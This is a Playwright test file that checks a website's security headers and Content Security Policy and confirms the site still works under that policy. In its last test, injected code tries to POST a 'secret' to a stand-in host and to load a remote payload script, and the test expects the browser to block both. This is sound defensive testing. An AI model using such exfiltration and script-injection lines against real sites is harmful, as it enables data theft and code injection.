import { expect, test } from "@playwright/test";

const pages = ["/", "/projects", "/timeline", "/contact", "/privacy_policy"];

test("security headers are set", async ({ request }) => {
  const response = await request.get("/");
  const headers = response.headers();
  const csp = headers["content-security-policy"];

  expect(csp).toContain("default-src 'self'");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("form-action 'self'");
  expect(csp).toContain("frame-ancestors 'none'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).not.toContain("unsafe-eval");
  expect(headers["x-content-type-options"]).toBe("nosniff");
  expect(headers["x-frame-options"]).toBe("DENY");
  expect(headers["referrer-policy"]).toBe("strict-origin-when-cross-origin");
  expect(headers["strict-transport-security"]).toContain("max-age=");
  expect(headers["permissions-policy"]).toContain("camera=()");
  expect(headers["x-powered-by"]).toBeUndefined();
});

// The policy must not break the site: no CSP violations while pages load and work.
for (const path of pages) {
  test(`${path} loads with no CSP violations or console errors`, async ({ page }) => {
    const problems: string[] = [];
    page.on("console", (message) => {
      if (message.type() === "error") problems.push(message.text());
    });
    page.on("pageerror", (error) => problems.push(error.message));

    await page.goto(path);
    await page.waitForLoadState("networkidle");
    expect(problems).toEqual([]);
  });
}

test("interactive parts still work under the policy", async ({ page }) => {
  const problems: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error") problems.push(message.text());
  });

  await page.goto("/projects");
  await page.getByRole("button", { name: "Mods" }).click();
  await expect(page.getByRole("button", { name: "Mods" })).toHaveAttribute("aria-pressed", "true");

  await page.goto("/contact");
  await page.getByRole("button", { name: "Send message" }).click();
  await expect(page.getByText("Please tell me your name.")).toBeVisible();

  expect(problems).toEqual([]);
});

test("injected code cannot send data to another origin", async ({ page }) => {
  const blocked: string[] = [];
  page.on("console", (message) => {
    if (/Content Security Policy/i.test(message.text())) blocked.push(message.text());
  });
  await page.goto("/");

  // The browser refuses these before any request leaves the page.
  const fetchResult = await page.evaluate(() =>
    fetch("https://exfiltration.invalid/collect", { method: "POST", body: "secret" }).then(
      () => "sent",
      () => "blocked",
    ),
  );
  expect(fetchResult).toBe("blocked");

  const scriptResult = await page.evaluate(
    () =>
      new Promise<string>((resolve) => {
        const script = document.createElement("script");
        script.src = "https://exfiltration.invalid/payload.js";
        script.onload = () => resolve("loaded");
        script.onerror = () => resolve("blocked");
        document.head.append(script);
      }),
  );
  expect(scriptResult).toBe("blocked");
  expect(blocked.length).toBeGreaterThanOrEqual(2);
});
